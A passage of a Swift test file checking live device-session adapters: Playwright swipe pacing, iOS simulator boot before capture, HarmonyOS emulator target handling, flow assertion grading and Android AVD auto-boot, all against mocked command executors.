            return RuntimeCommandOutput(exitCode: 0, stdoutString: "ok\n")
        }
        let mergeRaceManager = LiveSessionManager(executor: mergeRaceMock, sessionsFileURL: mergeRaceFile)
        mergeRaceManagerRef = mergeRaceManager
        _ = try mergeRaceManager.start(platform: .android, options: LiveStartOptions(posture: .phone))
        _ = try mergeRaceManager.navigate(manifest: navRaceManifest, routeId: "settings", platform: .android)
        let merged = mergeRaceManager.activeSession(for: .android)
        #expect(merged?.posture == .unfolded)
        #expect(merged?.metadata["routeId"] == "settings")

        // WebLiveAdapter Playwright script honors swipe durationMs via pre-step deadline pacing with zero post-endpoint dwell
        let web = WebLiveAdapter(executor: mock)
        let swipeCmd = try web.buildPlaywrightActionCommand(
            url: "http://127.0.0.1:5173/home",
            theme: .light,
            viewportWidth: 1440,
            viewportHeight: 900,
            actionPayload: ["kind": "swipe", "x1": "10", "y1": "20", "x2": "200", "y2": "20", "durationMs": "64"],
            outputPath: nil,
            host: nil
        )
        let zeroSwipeCmd = try web.buildPlaywrightActionCommand(
            url: "http://127.0.0.1:5173/home",
            theme: .light,
            viewportWidth: 1440,
            viewportHeight: 900,
            actionPayload: ["kind": "swipe", "x1": "10", "y1": "20", "x2": "200", "y2": "20", "durationMs": "0"],
            outputPath: nil,
            host: nil
        )
        #expect(swipeCmd.arguments[1].contains("act.durationMs ?? 250"))
        #expect(swipeCmd.arguments[1].contains("const startTime = Date.now()"))

        // Behavioral Node execution using an in-memory mock playwright module (gated on local node availability)
        let realExec = ProcessCommandExecutor()
        if ToolProber(executor: realExec).probeTool("node", versionArgs: ["--version"]).available {
            let harness = """
            const Module = require('module');
            const events = [];
            let fakeNow = 1000;
            Date.now = () => fakeNow;
            const origLoad = Module._load;
            Module._load = function(req, parent, isMain) {
              if (req === 'playwright') {
                return {
                  chromium: {
                    launch: async () => ({
                      newContext: async () => ({
                        newPage: async () => ({
                          goto: async () => {},
                          waitForTimeout: async (ms) => { events.push({ t: 'wait', ms }); fakeNow += ms; },
                          mouse: {
                            move: async (x, y) => { events.push({ t: 'move', x, y, now: fakeNow }); },
                            down: async () => { events.push({ t: 'down', now: fakeNow }); },
                            up: async () => { events.push({ t: 'up', now: fakeNow }); }
                          }
                        })
                      }),
                      close: async () => { console.log(JSON.stringify(events)); }
                    })
                  }
                };
              }
              return origLoad.apply(this, arguments);
            };
            """ + "\n" + swipeCmd.arguments[1]

            let nodeOut = try realExec.execute(RuntimeCommandSpec(executable: "node", arguments: ["-e", harness, swipeCmd.arguments[2]]))
            try #require(nodeOut.exitCode == 0)
            let events = try #require(JSONSerialization.jsonObject(with: nodeOut.stdout) as? [[String: Any]])
            try #require(events.count >= 10)
            // Sequence: move(start), down, [wait, move] * 4, up — zero wait after final move!
            #expect(events.last?["t"] as? String == "up")
            #expect(events[events.count - 2]["t"] as? String == "move")
            #expect((events[events.count - 2]["x"] as? Double) == 200.0)
            #expect((events.last?["now"] as? Double) == (events[events.count - 2]["now"] as? Double))
            #expect((events.last?["now"] as? Double) == 1064.0)

            // durationMs: "0" must perform zero waits (no 0 || 250 fallback)
            let zeroOut = try realExec.execute(RuntimeCommandSpec(executable: "node", arguments: ["-e", harness, zeroSwipeCmd.arguments[2]]))
            try #require(zeroOut.exitCode == 0)
            let zeroEvents = try #require(JSONSerialization.jsonObject(with: zeroOut.stdout) as? [[String: Any]])
            #expect(!zeroEvents.contains { ($0["t"] as? String) == "wait" })
            #expect(zeroEvents.last?["t"] as? String == "up")

            // Huge durationMs (24h) must be capped at 30,000ms
            let hugeSwipeCmd = try web.buildPlaywrightActionCommand(
                url: "http://127.0.0.1:5173/home",
                theme: .light,
                viewportWidth: 1440,
                viewportHeight: 900,
                actionPayload: ["kind": "swipe", "x1": "10", "y1": "20", "x2": "200", "y2": "20", "durationMs": "86400000"],
                outputPath: nil,
                host: nil
            )
            let hugeOut = try realExec.execute(RuntimeCommandSpec(executable: "node", arguments: ["-e", harness, hugeSwipeCmd.arguments[2]]))
            try #require(hugeOut.exitCode == 0)
            let hugeEvents = try #require(JSONSerialization.jsonObject(with: hugeOut.stdout) as? [[String: Any]])
            try #require(hugeEvents.count >= 4)
            #expect((hugeEvents.last?["now"] as? Double) == 31000.0)
        }
    }

    // MARK: - iOS Boot-Before-Capture & HarmonyOS Empty-Target Guards (#1902)

    @Test("IOSLiveAdapter selects newest available iPhone UDID and executes boot + bootstatus -b before screenshot")
    func iosBootBeforeCaptureAndNewestIPhoneSelection() throws {
        let availableJSON = """
        {
          "devices": {
            "com.apple.CoreSimulator.SimRuntime.watchOS-11-5": [
              { "udid": "WATCH-1", "name": "Apple Watch", "isAvailable": true, "state": "Shutdown", "deviceTypeIdentifier": "com.apple.CoreSimulator.SimDeviceType.Apple-Watch" }
            ],
            "com.apple.CoreSimulator.SimRuntime.iOS-18-6": [
              { "udid": "IPHONE-186", "name": "iPhone 16 Pro", "isAvailable": true, "state": "Shutdown", "deviceTypeIdentifier": "com.apple.CoreSimulator.SimDeviceType.iPhone-16-Pro" }
            ],
            "com.apple.CoreSimulator.SimRuntime.iOS-27-2": [
              { "udid": "UNAVAIL-272", "name": "iPhone 18 Unavailable", "isAvailable": false, "state": "Shutdown", "deviceTypeIdentifier": "com.apple.CoreSimulator.SimDeviceType.iPhone-18-Pro" },
              { "udid": "IPAD-272", "name": "iPad Pro 13-inch", "isAvailable": true, "state": "Shutdown", "deviceTypeIdentifier": "com.apple.CoreSimulator.SimDeviceType.iPad-Pro" },
              { "udid": "IPHONE-272", "name": "iPhone 18 Pro", "isAvailable": true, "state": "Shutdown", "deviceTypeIdentifier": "com.apple.CoreSimulator.SimDeviceType.iPhone-18-Pro" }
            ],
            "com.apple.CoreSimulator.SimRuntime.iOS-27-2-iPhone19-4": [
              { "udid": "DUO-272", "name": "iPhone Duo", "isAvailable": true, "state": "Shutdown", "deviceTypeIdentifier": "com.apple.CoreSimulator.SimDeviceType.iPhone-Duo" }
            ]
          }
        }
        """
        #expect(IOSLiveAdapter.selectNewestAvailableIPhoneUDID(from: Data(availableJSON.utf8)) == "IPHONE-272")

        let fakePNG = Data([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x01, 0x02])
        final class BootSequenceState: @unchecked Sendable {
            var booted = false
        }
        let state = BootSequenceState()
        let mock = MockCommandExecutor { spec in
            if spec.executable == "xcrun" && spec.arguments == ["simctl", "list", "devices", "booted", "-j"] {
                let json = state.booted
                    ? #"{"devices":{"com.apple.CoreSimulator.SimRuntime.iOS-27-2":[{"udid":"IPHONE-272","name":"iPhone 18 Pro","state":"Booted","deviceTypeIdentifier":"com.apple.CoreSimulator.SimDeviceType.iPhone-18-Pro"}]}}"#
                    : #"{"devices":{"com.apple.CoreSimulator.SimRuntime.iOS-27-2":[]}}"#
                return RuntimeCommandOutput(exitCode: 0, stdoutString: json)
            }
            if spec.executable == "xcrun" && spec.arguments == ["simctl", "list", "devices", "available", "-j"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: availableJSON)
            }
            if spec.executable == "xcrun" && spec.arguments == ["simctl", "boot", "IPHONE-272"] {
                state.booted = true
                return RuntimeCommandOutput(exitCode: 0)
            }
            if spec.executable == "xcrun" && spec.arguments == ["simctl", "bootstatus", "IPHONE-272", "-b"] {
                return RuntimeCommandOutput(exitCode: 0)
            }
            if spec.executable == "xcrun" && spec.arguments.prefix(3) == ["simctl", "io", "IPHONE-272"] {
                if let outPath = spec.arguments.last {
                    try? fakePNG.write(to: URL(fileURLWithPath: outPath))
                }
                return RuntimeCommandOutput(exitCode: 0)
            }
            return RuntimeCommandOutput(exitCode: 1, stdoutString: "", stderrString: "Unexpected command: \(spec.displayString)")
        }

        let adapter = IOSLiveAdapter(executor: mock)
        let tmpOut = FileManager.default.temporaryDirectory
            .appendingPathComponent("faber-ios-boot-cap-\(UUID().uuidString).png")
        defer { try? FileManager.default.removeItem(at: tmpOut) }

        // Capture directly from cold/unbooted state (e.g. stale "booted" session) boots & awaits bootstatus -b first
        let staleSession = LiveSession(
            sessionId: "ios-stale",
            platform: .ios,
            device: "booted",
            posture: .phone,
            host: "local",
            status: "running",
            startedAt: "2026-12-16T00:00:00Z"
        )
        let cap = try adapter.capture(outputPath: tmpOut.path, session: staleSession)
        #expect(cap.ok)
        #expect(cap.bytes == fakePNG.count)

        let executedArgs = mock.executedSpecs.map { $0.arguments }
        #expect(executedArgs.contains(["simctl", "list", "devices", "booted", "-j"]))
        #expect(executedArgs.contains(["simctl", "list", "devices", "available", "-j"]))
        #expect(executedArgs.contains(["simctl", "boot", "IPHONE-272"]))
        #expect(executedArgs.contains(["simctl", "bootstatus", "IPHONE-272", "-b"]))
        #expect(executedArgs.contains(["simctl", "io", "IPHONE-272", "screenshot", tmpOut.path]))

        // Subsequent start when already booted skips `simctl boot` and reuses booted UDID
        let countBeforeStart = mock.executedSpecs.count
        let session = try adapter.start(options: LiveStartOptions())
        #expect(session.device == "IPHONE-272")
        let startCmds = mock.executedSpecs.dropFirst(countBeforeStart).map { $0.arguments }
        #expect(!startCmds.contains(["simctl", "boot", "IPHONE-272"]))
    }

    @Test("HarmonyOSLiveAdapter rejects Android emulator binary and handles [Empty] hdc targets without hardcoding Huawei_Phone")
    func harmonyProbeRejectsAndroidEmulatorAndHandlesEmptyTargets() throws {
        // 1. Android SDK's lowercase `emulator` matched via APFS case-insensitivity must be rejected
        let androidCollisionMock = MockCommandExecutor { spec in
            if spec.executable == "which" && spec.arguments == ["hdc"] {
                return RuntimeCommandOutput(exitCode: 1, stdoutString: "", stderrString: "hdc not found")
            }
            if spec.executable == "which" && spec.arguments == ["Emulator"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/opt/android-sdk/Android/sdk/emulator/Emulator\n")
            }
            if spec.executable.contains("/Android/sdk/emulator/Emulator") {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "Android emulator version 36.1.9.0\n")
            }
            return RuntimeCommandOutput(exitCode: 1)
        }
        let collisionAdapter = HarmonyOSLiveAdapter(executor: androidCollisionMock, emulatorBootWaitMilliseconds: 0)
        let collisionProbe = collisionAdapter.probe(host: nil)
        #expect(collisionProbe.available == false)
        #expect(collisionProbe.tools.allSatisfy { !$0.available })
        #expect(throws: LiveRuntimeError.self) {
            _ = try collisionAdapter.start(options: LiveStartOptions())
        }
        // Must NEVER invoke Android emulator with hardcoded Huawei_Phone
        #expect(!androidCollisionMock.executedSpecs.contains(where: { $0.arguments.contains("Huawei_Phone") }))

        // 2. hdc installed, hdc list targets == [Empty], Emulator -list == empty -> probe unavailable, capture throws clear error
        let emptyTargetsMock = MockCommandExecutor { spec in
            if spec.executable == "which" && spec.arguments == ["hdc"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/opt/deveco/bin/hdc\n")
            }
            if spec.executable == "/opt/deveco/bin/hdc" && spec.arguments == ["-v"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "Ver: 3.0.0\n")
            }
            if spec.executable == "which" && spec.arguments == ["Emulator"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/opt/deveco/bin/Emulator\n")
            }
            if spec.executable == "/opt/deveco/bin/Emulator" && spec.arguments == ["-version"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "DevEco Emulator 5.0\n")
            }
            if spec.executable == "hdc" && spec.arguments == ["list", "targets"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "[Empty]\n")
            }
            if spec.executable == "Emulator" && spec.arguments == ["-list"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "")
            }
            return RuntimeCommandOutput(exitCode: 1)
        }
        let emptyAdapter = HarmonyOSLiveAdapter(executor: emptyTargetsMock, emulatorBootWaitMilliseconds: 0)
        let emptyProbe = emptyAdapter.probe(host: nil)
        #expect(emptyProbe.available == false)
        #expect(emptyProbe.devices.isEmpty)
        #expect(throws: LiveRuntimeError.self) {
            _ = try emptyAdapter.capture(outputPath: "/tmp/never.png", session: nil)
        }
        #expect(!emptyTargetsMock.executedSpecs.contains(where: { $0.arguments.contains("Huawei_Phone") }))

        // 3. hdc list targets initially [Empty] + Emulator -list has real emulator -> boots real emulator and captures
        let fakePNG = Data([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x55])
        final class HarmonyBootState: @unchecked Sendable {
            var port: String?
        }
        let hState = HarmonyBootState()
        let bootableMock = MockCommandExecutor { spec in
            if spec.executable == "which" {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/opt/deveco/bin/\(spec.arguments.first ?? "hdc")\n")
            }
            if spec.executable == "/opt/deveco/bin/Emulator" && spec.arguments == ["-version"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "DevEco Emulator 6.1\n")
            }
            if spec.executable == "Emulator" && spec.arguments == ["-list"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "Huawei_Mate_XT\n")
            }
            if spec.executable == "/bin/sh" && spec.arguments.last?.contains("Emulator -start 'Huawei_Mate_XT'") == true {
                hState.port = spec.arguments.last?.firstMatch(of: /-hdcPort ([0-9]+)/).map { String($0.1) }
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "started\n")
            }
            if spec.executable == "hdc" && spec.arguments == ["list", "targets"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: hState.port.map { "127.0.0.1:\($0)\n" } ?? "[Empty]\n")
            }
            if spec.executable == "hdc" && spec.arguments.contains("cat") {
                return RuntimeCommandOutput(exitCode: 0, stdout: fakePNG, stderr: Data())
            }
            return RuntimeCommandOutput(exitCode: 0, stdoutString: "ok\n")
        }
        let bootAdapter = HarmonyOSLiveAdapter(executor: bootableMock, emulatorBootWaitMilliseconds: 0)
        let tmpHarmony = FileManager.default.temporaryDirectory
            .appendingPathComponent("faber-harmony-boot-\(UUID().uuidString).png")
        defer { try? FileManager.default.removeItem(at: tmpHarmony) }
        let harmonyCap = try bootAdapter.capture(outputPath: tmpHarmony.path, session: nil)
        #expect(harmonyCap.ok)
        #expect(harmonyCap.bytes == fakePNG.count)
        #expect(bootableMock.executedSpecs.contains(where: {
            $0.executable == "/bin/sh"
                && $0.arguments.last?.contains("nohup Emulator -start 'Huawei_Mate_XT'") == true
                && $0.arguments.last?.contains("-headLess") == false
                && $0.arguments.last?.contains("-streamOutput") == false
        }))
    }

    @Test("HarmonyOSLiveAdapter.start boots Emulator 6.1+ detached and polls hdc list targets until ready")
    func harmonyStartPollsHDCTargetsAfterDetachedLaunch() throws {
        final class PollState: @unchecked Sendable {
            var launched = false
            var port: String?
            var pollCount = 0
        }
        let state = PollState()
        let mock = MockCommandExecutor { spec in
            if spec.executable == "which" {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/opt/deveco/bin/\(spec.arguments.first ?? "hdc")\n")
            }
            if spec.executable.hasSuffix("/Emulator") && spec.arguments == ["-version"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "HarmonyOS Emulator :6.1.1.200\n")
            }
            if spec.executable == "Emulator" && spec.arguments == ["-list"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "HarmonyOS_Phone\n")
            }
            if spec.executable == "/bin/sh" && spec.arguments.last?.contains("nohup Emulator -start 'HarmonyOS_Phone'") == true {
                state.launched = true
                state.port = spec.arguments.last?.firstMatch(of: /-hdcPort ([0-9]+)/).map { String($0.1) }
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "")
            }
            if spec.executable == "hdc" && spec.arguments == ["list", "targets"] {
                if !state.launched {
                    return RuntimeCommandOutput(exitCode: 0, stdoutString: "[Empty]\n")
                }
                state.pollCount += 1
                if state.pollCount >= 2 {
                    return RuntimeCommandOutput(exitCode: 0, stdoutString: "127.0.0.1:\(state.port ?? "")\n")
                }
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "[Empty]\n")
            }
            return RuntimeCommandOutput(exitCode: 0, stdoutString: "ok\n")
        }

        let adapter = HarmonyOSLiveAdapter(
            executor: mock,
            emulatorBootWaitMilliseconds: 10,
            bootTimeoutSeconds: 5.0,
            bootPollIntervalMilliseconds: 10
        )
        let session = try adapter.start(options: LiveStartOptions())
        #expect(state.launched)
        #expect(state.pollCount >= 2)
        #expect(session.device == "127.0.0.1:\(state.port ?? "")")
        #expect(session.metadata["target"] == "127.0.0.1:\(state.port ?? "")")
        #expect(session.metadata["emulatorName"] == "HarmonyOS_Phone")
        #expect(mock.executedSpecs.allSatisfy { spec in
            !spec.displayString.contains("-headLess") && !spec.displayString.contains("-streamOutput")
        })
    }

    // MARK: - Wave 1: Flow Assertions, GraderBridge & Android AVD Auto-Boot

    @Test("LiveSessionManager.runFlow evaluates step.assertions genuinely, fails unverified/mismatched assertions, and wires conformance grader")
    func runFlowAssertionEvaluationAndGraderWiring() throws {
        let tmp = FileManager.default.temporaryDirectory
            .appendingPathComponent("faber-flow-assertions-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: tmp) }
        try FileManager.default.createDirectory(at: tmp, withIntermediateDirectories: true)

        // Generate 64x64 solid blank PNG (entropy = 0) and high-entropy textured PNG via Python zlib.
        let blankPNGURL = tmp.appendingPathComponent("blank.png")
        let richPNGURL = tmp.appendingPathComponent("rich.png")
        let genScript = """
        import struct, zlib, sys
        from pathlib import Path

        def write_png(path, rows):
            h = len(rows)
            w = len(rows[0]) // 4
            raw = b''.join(b'\\x00' + r for r in rows)
            def chunk(tag, data):
                return struct.pack('>I', len(data)) + tag + data + struct.pack('>I', zlib.crc32(tag + data) & 0xffffffff)
            ihdr = struct.pack('>IIBBBBB', w, h, 8, 6, 0, 0, 0)
            png = b'\\x89PNG\\r\\n\\x1a\\n' + chunk(b'IHDR', ihdr) + chunk(b'IDAT', zlib.compress(raw)) + chunk(b'IEND', b'')
            Path(path).write_bytes(png)

        blank_row = b'\\xff\\xff\\xff\\xff' * 64
        write_png(sys.argv[1], [blank_row] * 64)

        rich_rows = []
        for y in range(64):
            row = bytearray()
            for x in range(64):
                row.extend([(x * 5) % 256, (y * 7) % 256, ((x ^ y) * 11) % 256, 255])
            rich_rows.append(bytes(row))
        write_png(sys.argv[2], rich_rows)
        """
        let proc = Process()
        proc.executableURL = URL(fileURLWithPath: "/usr/bin/env")
        proc.arguments = ["python3", "-c", genScript, blankPNGURL.path, richPNGURL.path]
        try proc.run()
        proc.waitUntilExit()
        #expect(proc.terminationStatus == 0)

        let blankPNG = try Data(contentsOf: blankPNGURL)
        let richPNG = try Data(contentsOf: richPNGURL)

        final class FrameSelector: @unchecked Sendable {
            var useBlank = false
        }
        let selector = FrameSelector()
        let mock = MockCommandExecutor { spec in
            if let output = Self.foldableFixture(spec) { return output }
            if spec.executable == "which" {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/usr/local/bin/\(spec.arguments.first ?? "tool")\n")
            }
            if spec.executable == "adb" && spec.arguments.contains("screencap") {
                return RuntimeCommandOutput(exitCode: 0, stdout: selector.useBlank ? blankPNG : richPNG, stderr: Data())
            }
            return RuntimeCommandOutput(exitCode: 0, stdoutString: "ok\n")
        }

        let conformanceDir = URL(fileURLWithPath: #filePath)
            .deletingLastPathComponent()
            .deletingLastPathComponent()
            .deletingLastPathComponent()
            .appendingPathComponent("conformance", isDirectory: true)

        let manager = LiveSessionManager(
            executor: mock,
            sessionsFileURL: tmp.appendingPathComponent("sessions.json"),
            liveWallStateURL: tmp.appendingPathComponent("wall.json"),
            conformanceDirectory: conformanceDir
        )

        let manifest = RouteManifest(
            version: "1.0",
            app: "SampleApp",
            deepLinkScheme: "sample",
            routes: [
                RouteDefinition(id: "home", title: "Home", group: "Primary", deepLink: "sample://home", fixtures: [], platforms: [.android]),
                RouteDefinition(id: "settings", title: "Settings", group: "Secondary", deepLink: "sample://settings", fixtures: [], platforms: [.android]),
            ],
            flows: [
                RouteFlow(
                    id: "valid-posture-flow",
                    title: "Valid Posture Flow",
                    steps: [
                        RouteFlowStep(
                            fromRoute: "home",
                            action: RouteFlowAction(kind: .posture, posture: .unfolded),
                            toRoute: "home",
                            assertions: [
                                "route == home",
                                "posture == unfolded",
                                "layout == two-pane",
                                "screenshot.nonEmpty == true",
                                "visual.verdict == pass",
                            ]
                        ),
                    ]
                ),
                RouteFlow(
                    id: "mismatched-assertion-flow",
                    title: "Mismatched Assertion Flow",
                    steps: [
                        RouteFlowStep(
                            fromRoute: "home",
                            action: RouteFlowAction(kind: .posture, posture: .unfolded),
                            toRoute: "home",
                            assertions: ["layout == single-pane"]
                        ),
                    ]
                ),
                RouteFlow(
                    id: "unverified-ax-flow",
                    title: "Unverified AX Flow",
                    steps: [
                        RouteFlowStep(
                            fromRoute: "home",
                            action: RouteFlowAction(kind: .tap, x: 100, y: 120),
                            toRoute: "settings",
                            assertions: ["permissions.microphone.visible == true"]
                        ),
                    ]
                ),
            ]
        )

        // 1. Valid observable assertions + textured PNG pass GraderBridge verification
        selector.useBlank = false
        let passReport = try manager.runFlow(
            manifest: manifest,
            flowId: "valid-posture-flow",
            platform: .android,
            outputDirectory: tmp.appendingPathComponent("out-pass"),
            verifyVisual: true,
            assertionFacts: ["observedRoute": "home", "observedLayout": "two-pane"]
        )
        #expect(passReport.ok == true)
        #expect(passReport.steps.first?.assertionResults?.allSatisfy(\.passed) == true)
        #expect(passReport.steps.first?.visualGrade?.verdict == "PASS")

        // 2. Contradicted posture layout assertion MUST fail cleanly
        let mismatchReport = try manager.runFlow(
            manifest: manifest,
            flowId: "mismatched-assertion-flow",
            platform: .android,
            outputDirectory: tmp.appendingPathComponent("out-mismatch")
        )
        #expect(mismatchReport.ok == false)
        #expect(mismatchReport.steps.first?.ok == false)
        #expect(mismatchReport.errors.first?.contains("single-pane") == true)

        // 3. Unobserved AX assertion MUST fail instead of falsely passing
        let unverifiedReport = try manager.runFlow(
            manifest: manifest,
            flowId: "unverified-ax-flow",
            platform: .android,
            outputDirectory: tmp.appendingPathComponent("out-unverified")
        )
        #expect(unverifiedReport.ok == false)
        #expect(unverifiedReport.steps.first?.ok == false)

        // 4. Blank white PNG MUST fail verifyVisual (Shannon entropy < 0.5)
        selector.useBlank = true
        let blankReport = try manager.runFlow(
            manifest: manifest,
            flowId: "valid-posture-flow",
            platform: .android,
            outputDirectory: tmp.appendingPathComponent("out-blank"),
            verifyVisual: true,
            assertionFacts: ["observedRoute": "home", "observedLayout": "two-pane"]
        )
        #expect(blankReport.ok == false)
        #expect(blankReport.steps.first?.visualGrade?.verdict == "FAIL")
    }

    @Test("AndroidLiveAdapter auto-boots avd:<name> or idle AVD headlessly, waits for boot_completed, and resolves real ADB serial")
    func androidAutoBootsAVDHeadlessly() throws {
        final class AVDBootState: @unchecked Sendable {
            var bootSpawned = false
            var avdNameRequested: String?
        }
        let bootState = AVDBootState()

        let mock = MockCommandExecutor { spec in
            if spec.arguments.suffix(3) == ["emu", "avd", "name"] { return .init(exitCode: 0, stdoutString: "Pixel_Fold_API_35\nOK\n") }
            if spec.executable == "which" {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/opt/android/bin/\(spec.arguments.first ?? "adb")\n")
            }
            if spec.executable == "adb" && spec.arguments == ["devices"] {
                if bootState.bootSpawned {
                    return RuntimeCommandOutput(exitCode: 0, stdoutString: "List of devices attached\nemulator-5556\tdevice\n")
                }
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "List of devices attached\n\n")
            }
            if spec.executable == "emulator" && spec.arguments == ["-list-avds"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "Pixel_8_Pro_API_35\nPixel_Fold_API_35\n")
            }
            if spec.executable == "/bin/sh",
               let script = spec.arguments.last,
               script.contains("emulator -avd") {
                bootState.bootSpawned = true
                bootState.avdNameRequested = script
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "")
            }
            if spec.executable == "adb" && spec.arguments == ["-s", "emulator-5556", "shell", "getprop", "sys.boot_completed"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "1\n")
            }
            return RuntimeCommandOutput(exitCode: 0, stdoutString: "ok\n")
        }

        let adapter = AndroidLiveAdapter(executor: mock, bootTimeoutSeconds: 1.0, bootPollIntervalMilliseconds: 5)

        // Passing "avd:Pixel_Fold_API_35" must strip "avd:", launch headless emulator, and bind real serial "emulator-5556"
        let session = try adapter.start(options: LiveStartOptions(device: "avd:Pixel_Fold_API_35", posture: .phone))
        #expect(bootState.bootSpawned == true)
        #expect(bootState.avdNameRequested?.contains("Pixel_Fold_API_35") == true)
        #expect(session.device == "emulator-5556")
        #expect(session.metadata["serial"] == "emulator-5556")
        // Standard .phone posture must NOT fail running foldable `cmd device_state state`
        #expect(!mock.executedSpecs.contains(where: { $0.arguments.contains("device_state") }))
    }

    @Test("AndroidLiveAdapter ignores connected physical phones by default, prefers/boots emulator, and allows explicit physical opt-in (#2064)")
    func androidDefaultIgnoresPhysicalPhoneAndAllowsExplicitOptIn() throws {
        // Case 1: Both physical phone (listed FIRST) and emulator are connected -> default must pick emulator-5554
        let bothMock = MockCommandExecutor { spec in
            if spec.arguments.suffix(3) == ["emu", "avd", "name"] { return .init(exitCode: 0, stdoutString: "Pixel_8_Pro_API_35\nOK\n") }
            if spec.arguments.last == "sys.boot_completed" { return .init(exitCode: 0, stdoutString: "1\n") }
            if spec.executable == "which" {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/opt/android/bin/\(spec.arguments.first ?? "adb")\n")
            }
            if spec.executable == "adb" && spec.arguments == ["devices"] {
                return RuntimeCommandOutput(
                    exitCode: 0,
                    stdoutString: "List of devices attached\n4B051FDAP00123\tdevice\n192.0.2.10:5555\tdevice\nemulator-5554\tdevice\n"
                )
            }
            if spec.executable == "emulator" && spec.arguments == ["-list-avds"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "Pixel_8_Pro_API_35\n")
            }
            return RuntimeCommandOutput(exitCode: 0, stdoutString: "PNGDATA")
        }
        let bothAdapter = AndroidLiveAdapter(executor: bothMock, bootTimeoutSeconds: 1.0, bootPollIntervalMilliseconds: 5)
        let emuSession = try bothAdapter.start(options: LiveStartOptions(posture: .phone))
        #expect(emuSession.device == "emulator-5554")
        #expect(emuSession.metadata["serial"] == "emulator-5554")

        // Probe must order emulators & AVDs ahead of connected physical phones
        let probeStatus = bothAdapter.probe(host: nil)
        #expect(probeStatus.devices == ["emulator-5554", "avd:Pixel_8_Pro_API_35", "4B051FDAP00123", "192.0.2.10:5555"])

        // Nil-device capture when both physical phone and emulator exist must pin -s emulator-5554
        let tmpDir = FileManager.default.temporaryDirectory.appendingPathComponent("faber-android-2064-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: tmpDir) }
        let capPath = tmpDir.appendingPathComponent("emu.png").path
        let capReceipt = try bothAdapter.capture(outputPath: capPath, session: nil)
        #expect(capReceipt.commands.first?.contains("-s emulator-5554") == true)

        // Explicit opt-in to physical device serial must still succeed
        let explicitPhysical = try bothAdapter.start(options: LiveStartOptions(device: "4B051FDAP00123", posture: .phone))
        #expect(explicitPhysical.device == "4B051FDAP00123")
        #expect(explicitPhysical.metadata["serial"] == "4B051FDAP00123")

        // Case 2: ONLY a physical phone is connected, and an AVD exists -> must boot AVD and NEVER grab physical phone while polling
        final class PollState: @unchecked Sendable {
            var bootSpawned = false
            var pollCount = 0
        }
        let pollState = PollState()
        let physicalPlusAVDMock = MockCommandExecutor { spec in
            if spec.arguments.suffix(3) == ["emu", "avd", "name"] { return .init(exitCode: 0, stdoutString: "Pixel_8_Pro_API_35\nOK\n") }
            if spec.executable == "which" {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/opt/android/bin/\(spec.arguments.first ?? "adb")\n")
            }
            if spec.executable == "adb" && spec.arguments == ["devices"] {
                if pollState.bootSpawned {
                    pollState.pollCount += 1
                    // On first poll after spawn, emulator hasn't appeared yet — only physical phone is listed.
                    // Adapter MUST NOT grab 4B051FDAP00123 during boot polling!
                    if pollState.pollCount == 1 {
                        return RuntimeCommandOutput(exitCode: 0, stdoutString: "List of devices attached\n4B051FDAP00123\tdevice\n")
                    }
                    return RuntimeCommandOutput(exitCode: 0, stdoutString: "List of devices attached\n4B051FDAP00123\tdevice\nemulator-5556\tdevice\n")
                }
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "List of devices attached\n4B051FDAP00123\tdevice\n")
            }
            if spec.executable == "emulator" && spec.arguments == ["-list-avds"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "Pixel_8_Pro_API_35\n")
            }
            if spec.executable == "/bin/sh",
               let script = spec.arguments.last,
               script.contains("emulator -avd") {
                pollState.bootSpawned = true
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "")
            }
            if spec.executable == "adb" && spec.arguments == ["-s", "emulator-5556", "shell", "getprop", "sys.boot_completed"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "1\n")
            }
            if spec.executable == "adb" && spec.arguments == ["-s", "4B051FDAP00123", "shell", "getprop", "sys.boot_completed"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "1\n")
            }
            return RuntimeCommandOutput(exitCode: 0, stdoutString: "ok\n")
        }
        let bootAdapter = AndroidLiveAdapter(executor: physicalPlusAVDMock, bootTimeoutSeconds: 2.0, bootPollIntervalMilliseconds: 5)
        let bootedSession = try bootAdapter.start(options: LiveStartOptions(posture: .phone))
        #expect(pollState.bootSpawned == true)
        #expect(bootedSession.device == "emulator-5556")
        #expect(!physicalPlusAVDMock.executedSpecs.contains(where: { $0.arguments.contains("4B051FDAP00123") }))

        // Case 3: ONLY a physical phone is connected and NO AVDs exist -> default start, capture, navigate, input must refuse; stop must not run emu kill
        let physicalOnlyMock = MockCommandExecutor { spec in
            if spec.executable == "which" {
